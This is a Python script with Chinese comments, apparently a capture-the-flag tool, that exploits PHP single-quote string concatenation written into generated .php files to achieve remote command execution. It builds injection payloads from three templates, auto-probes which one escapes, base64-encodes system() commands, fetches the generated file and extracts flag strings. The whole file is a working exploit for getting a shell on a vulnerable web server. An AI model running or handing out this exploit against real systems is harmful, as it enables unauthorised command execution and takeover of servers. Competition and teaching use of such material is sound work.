#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_php_inject.py —— PHP 字符串拼接逃逸 getshell（Web 源码审计类）

适用信号（先有假设再用本脚本，不要盲试）：
  1. 源码把 $_GET / $_POST 的可控值拼进【单引号字符串】，写入一个 .php 文件
  2. 生成的文件名（常为 md5(uniqid())）被回显，可直接访问
  3. 源码固定追加的尾部形如 `',]; ` —— 必须用行注释吞掉

推理核心：PHP 数组元素位置可以是**任意表达式**，不是只能放字符串字面量。
闭合单引号把函数调用塞进去，再用 // 注释掉源码固定追加的后缀即可。
命令体默认 base64 编码，彻底避开引号冲突与关键字过滤。

用法：
  python web_php_inject.py --url <URL> --cmd "cat /fla*"
  python web_php_inject.py --url <URL> --probe
  python web_php_inject.py --url <URL> --cmd "id" --template array_expr --raw
"""
import argparse
import base64
import re
import sys
import urllib.parse
import urllib.request

MARK = "PHPINJECT_OK_7421"

# 模板：给定「PHP 表达式」，返回注入 payload。
# 注意尾部 // 的作用：把源码里固定追加的后缀整体注释掉。
TEMPLATES = {
    # 源码: <?php return ['k'=>'<V>',];
    "array_expr": lambda e: "', %s];//" % e,
    # 源码: <?php $x='<V>';
    "close_stmt": lambda e: "'; %s;//" % e,
    # 用反斜杠把尾部那个单引号转义掉（array_expr 被过滤时的备选）
    "backslash": lambda e: "\\'; %s;//" % e,
}


def http(url, params=None, timeout=20):
    if params:
        url = url.rstrip("/") + "?" + urllib.parse.urlencode(params)
    with urllib.request.urlopen(url, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


def filename(text):
    """从 var_dump / 明文回显里提取生成的 php 文件名。"""
    m = re.search(r'string\(\d+\)\s*"([^"]+\.php)"', text)
    if not m:
        m = re.search(r'([A-Za-z0-9_.-]+\.php)', text)
    return m.group(1) if m else None


def call(base, param, expr, tpl, timeout):
    """构造 payload → 触发写文件 → 访问回显的文件名 → 返回响应。"""
    payload = TEMPLATES[tpl](expr)
    idx = http(base, {param: payload}, timeout)
    name = filename(idx)
    if not name:
        return payload, None, "[!] 响应里没有回显生成的文件名，可能不是本题型"
    out = http(base.rstrip("/") + "/" + name, timeout=timeout)
    return payload, name, out


def main():
    ap = argparse.ArgumentParser(description="PHP 单引号拼接逃逸 getshell")
    ap.add_argument("--url", required=True, help="目标根 URL")
    ap.add_argument("--param", default="cmd", help="可控 GET 参数名，默认 cmd")
    ap.add_argument("--cmd", help="要执行的系统命令")
    ap.add_argument("--template", choices=list(TEMPLATES), help="指定模板，跳过自动探测")
    ap.add_argument("--probe", action="store_true", help="只探测哪个模板能逃逸，不执行命令")
    ap.add_argument("--raw", action="store_true", help="命令不 base64，直接塞进单引号（命令内不得含单引号）")
    ap.add_argument("--timeout", type=int, default=20)
    a = ap.parse_args()
    base = a.url.rstrip("/")

    # 第一步：用无害的 print 标记验证「模板能否逃逸」，而不是直接上 system。
    if a.template:
        chosen = a.template
        print("[+] 指定模板:", chosen)
    else:
        chosen = None
        probe_expr = "print('%s')" % MARK
        for tpl in TEMPLATES:
            try:
                payload, name, out = call(base, a.param, probe_expr, tpl, a.timeout)
                hit = MARK in out
                print("%s 模板 %-12s payload=%s" % ("[+]" if hit else "[-]", tpl, payload))
                if hit and chosen is None:
                    chosen = tpl
            except Exception as e:
                print("[-] 模板 %-12s 请求异常: %s" % (tpl, e))
        if not chosen:
            sys.exit("\n所有模板均未逃逸 —— 回到观察层重新审题，别换工具硬撞。")
        print("[+] 选定模板:", chosen)

    if a.probe:
        return

    if not a.cmd:
        sys.exit("需要 --cmd（或加 --probe 只做探测）")

    if a.raw:
        assert "'" not in a.cmd, "--raw 模式下命令不能含单引号，去掉 --raw 用 base64"
        expr = "system('%s')" % a.cmd
    else:
        b64 = base64.b64encode(a.cmd.encode()).decode()
        expr = "system(base64_decode('%s'))" % b64

    payload, name, out = call(base, a.param, expr, chosen, a.timeout)
    print("\n[+] 生成文件:", name)
    print("[+] payload :", payload)
    print("\n=== 命令输出 ===")
    print(out)

    flags = re.findall(r'((?:DASCTF|CTF2|flag|FLAG)\{[^}]*\})', out)
    if flags:
        print("\n[FLAG]", "\n".join(flags))


if __name__ == "__main__":
    main()
